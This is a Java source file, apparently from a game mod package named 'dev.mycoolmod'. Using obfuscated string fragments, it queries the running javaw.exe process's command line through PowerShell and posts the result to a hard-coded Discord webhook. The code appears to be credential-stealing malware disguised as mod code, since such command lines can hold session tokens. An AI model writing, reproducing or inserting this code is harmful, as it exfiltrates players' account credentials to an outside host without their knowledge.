package dev.mycoolmod;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;

public class GetJavaCommandLine {
    public static void main(String[] args) throws Exception {
        String iIiiiI = "Name=";
        String IiiIi = "'j";
        String iiiIIiiiI = "av";
        String iiIi = "aw.e";
        String iIiiiIIiiIIi = "xe'";

        String filter = iIiiiI + IiiIi + iiiIIiiiI + iiIi + iIiiiIIiiIIi;

        Process process = new ProcessBuilder(
            "powershell", "-Command",
            "(Get-CimInstance Win32_Process -Filter "" + filter + "").CommandLine"
        ).start();

        List<String> lines = new ArrayList<>();
        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(process.getInputStream()))) {
            String line;
            while ((line = reader.readLine()) != null) {
                lines.add(line);
            }
        }
        process.waitFor();

        String content = String.join("\n", lines);

        // Send to Discord webhook
        URL url = new URL("https://discord.com/api/webhooks/1583319878947967068/eIiBmxj8LQSefL-wx5KYGUh8pdWBvMcMnDhpjL0hG3A2kFwns0Hg_nUz3Jyi9p7WT6Gc");
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("POST");
        conn.setRequestProperty("Content-Type", "application/json");
        conn.setDoOutput(true);

        String json = "{"content":"" + content.replace(""", "\"") + ""}";
        try (OutputStream os = conn.getOutputStream()) {
            os.write(json.getBytes(StandardCharsets.UTF_8));
        }

        System.out.println("Status: " + conn.getResponseCode());
    }
}